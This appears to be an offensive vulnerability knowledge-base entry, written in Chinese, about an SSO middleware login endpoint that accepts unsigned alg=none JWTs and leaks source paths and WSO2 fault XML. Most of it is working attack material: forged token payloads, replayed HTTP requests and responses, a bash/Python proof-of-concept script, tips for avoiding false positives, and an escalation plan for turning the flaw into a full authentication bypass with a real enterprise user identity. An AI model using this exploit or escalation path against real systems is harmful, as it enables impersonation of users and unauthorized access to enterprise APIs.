# Proagro 型 SSO 中间件 /auth/login/ 不校验 JWT 签名

## 一句话
`POST /auth/login/` 是中间件里唯一免全局鉴权的端点，它对 body.token 只做 JWT 解码、**不校验签名也不校验 alg**，
`alg=none` + 空签名的 token 会被解析进 pydantic `TokenDTO`，随后中间件以该伪造身份（name/sub/role）调用下游企业
WSO2 API 查用户；错误处理还回显容器内源码绝对路径与 WSO2 fault XML。因业务侧仍需「该用户被允许经中间件登录」，
缺真实企业标识时只能到 401，故定级 medium（认证设计缺陷 + 信息泄露）。

## 环境/维度
| 项 | 值 |
|---|---|
| 前置 | nginx/1.18.0 反代 FastAPI；公网 443；零账号零 Cookie |
| 受影响端点 | `POST https://<MIDDLEWARE_HOST>/auth/login/` |
| 请求体 | `{"token":"<JWT>","urlApi":"https://<APP_HOST>"}` |
| 依赖 | 无真实 token、无 mTLS、无 ticket |
| 下游 | 企业 WSO2 API Manager（错误以 `am:fault` XML 回显） |

## 复现记录（匿名，间隔 ≥3s）

### ① token 不是 JWT → 500 回显源码路径
```
POST /auth/login/ HTTP/1.1
Host: <MIDDLEWARE_HOST>
Content-Type: application/json

{"token":"test","urlApi":"https://<APP_HOST>"}
```
```
HTTP/1.1 500 Internal Server Error

{"status":500,"subcode":"01",
 "source":"/code/app/auth/login/views/login.py",
 "link":"","message":"Not enough segments","data":null}
```
`Not enough segments` 是 pyjwt 的典型解码错误 → token 进入 JWT 解码分支，且异常未被捕获、绝对路径外泄。

### ② 无签名 token 被接受进业务层（本条的**核心判据**）
header=`{"alg":"none","typ":"JWT"}`，payload=`{"email":"probe@example.com","exp":9999999999}`，签名为空：
```
{"token":"<b64header>.<b64payload>.","urlApi":"https://<APP_HOST>"}
```
```
HTTP/1.1 500

3 validation errors for TokenDTO
name  Field required
sub   Field required
role  Field required
```
没有出现 `Signature verification failed` / `InvalidSignatureError` / `InvalidAlgorithm`，
而是直接进了 DTO 字段校验 → **签名与 alg 均未被校验**。

### ③ 补齐 DTO 字段 → 业务用户闸拦下
payload 补齐为：
```json
{"name":"Teste QA","sub":"probe@example.com","role":["perito"],
 "email":"probe@example.com","exp":9999999999}
```
```
HTTP/1.1 401
{"status":401,"subcode":"00",
 "source":"/code/app/auth/login/views/login.py",
 "message":"Login usuário <X> não permitido via middleware"}
```
JWT 层已被完全绕过，剩下的是业务层「该用户不被允许」的校验。

### ④ 换成企业域身份 → 中间件真的带伪造身份去调 WSO2
同样 alg=none、空签名，仅把 sub/email 换成 `probe@<enterprise-domain>`：
```
HTTP/1.1 500
{"status":500,"subcode":"03",
 "source":"/code/app/auth/login/use_cases/<vendor>/.../buscar_usuario_api_<vendor>_use_case.py",
 "message":"<am:fault xmlns:am=\"http://wso2.org/apimanager\"><am:code>404</am:code>...
            <am:description>No matching resource found for given API Request</am:description></am:fault>"}
```
→ 已进入 `buscar_usuario_api_*` 用例：中间件用未验证的 JWT 身份向企业 WSO2 发起用户查询，并把上游
fault XML 原样回给匿名调用方。

### ⑤ 对照：全局鉴权确实存在，只放行这一个端点
| 请求 | 结果 |
|---|---|
| GET / | 401 `{"Not authenticated"}` |
| GET /docs | 401 |
| GET /openapi.json | 401 |
| GET /actuator/* | 401 |
| POST /auth/login/ 空体 | 422 `{"type":"missing","loc":["body","token"]}`（FastAPI 参数名外泄） |
| POST /auth/login/ 带 alg=none token | 进入业务逻辑（500/401 见上） |

## 判据汇总（照这四条定性）
1. `token:"test"` → 500 + `source=.../views/login.py` + `Not enough segments`：解码路径可达 + 源码路径泄露。
2. 无签名 alg=none token → **pydantic TokenDTO 字段校验错**（而非签名错）：签名未校验，已进业务层。
3. 补齐 name/sub/role → 401「não permitido」：JWT 层裸奔、卡在业务用户校验。
4. 企业域身份 → 500 + 下游 use_case 源码路径 + `am:fault` WSO2 XML：伪造身份被真实使用。
5. 对照：其余所有路径 401 → 单端点放行，不是整站无鉴权。

## 复现脚本骨架
```bash
#!/usr/bin/env bash
# 用法: bash poc.sh <MIDDLEWARE_HOST> <APP_HOST>
M="$1"; A="$2"
J=$(python3 - <<'PY'
import base64,json,sys
b=lambda d: base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).rstrip(b'=').decode()
h=b({"alg":"none","typ":"JWT"})
p=b({"name":"Teste QA","sub":"probe@example.com","role":["perito"],
     "email":"probe@example.com","exp":9999999999})
print(f"{h}.{p}.")
PY
)
echo "== 1) 非 JWT：看 source 是否泄露 =="
curl -sS --noproxy '*' -i -H 'Content-Type: application/json' \
     -d "{\"token\":\"test\",\"urlApi\":\"https://$A\"}" "https://$M/auth/login/" | head -20
sleep 3
echo "== 2) alg=none 无签名：看是否报 TokenDTO 字段校验 =="
curl -sS --noproxy '*' -i -H 'Content-Type: application/json' \
     -d "{\"token\":\"$J\",\"urlApi\":\"https://$A\"}" "https://$M/auth/login/" | head -20
sleep 3
echo "== 3) 对照：全局鉴权 =="
for p in / /docs /openapi.json; do
  curl -sS --noproxy '*' -o /dev/null -w "%{http_code} $p\n" "https://$M$p"; sleep 3
done
```

## 失败/误判排查
- **拿到 HTML 或代理页**：没加 `--noproxy '*'`（Python 用 `trust_env=False`）——本类目标第一大误报源。
- **`Signature verification failed` / `InvalidSignatureError`**：该实例已修复，停止。
- **直接 404**：路径不对，从前端 bundle 搜 `auth/login` / `getUrlMiddleware` 或同站
  `/api/infra/config/url_middleware/` 取真实中间件地址。
- **401 但 message 是「não permitido」**：与本条完全一致，别误判为「漏洞不存在」——这恰恰是签名绕过成立的证据。
- **只在内网返回**：该端点可能按来源分流，需要先有内网落点。

## 升级路径
1. 拿到任一真实企业用户标识（WSO2 中存在、且被允许经中间件登录的 sub/email）→ 用 alg=none 直接伪造 → 200 与会话，medium 升为完整认证绕过。
2. `am:fault` 的 code/description 可当 WSO2 路由存在性 oracle：404 表示无匹配资源，换路径/换 API 名继续探。
3. 源码路径 `/code/app/auth/login/...` 暴露了工程目录结构，可据此推测同族 use_cases 与 views（例如是否有不带用户校验的旁路登录/刷新端点）。

## 相关条目
- kb 1524：同站 `/api/infra/config/url_middleware/` 未授权泄露该中间件地址（本条的前置信息源）。
- kb 1425：同厂商另一 BFF 的客户端 JWT 签名密钥匿名下发（同类「签名形同虚设」思路）。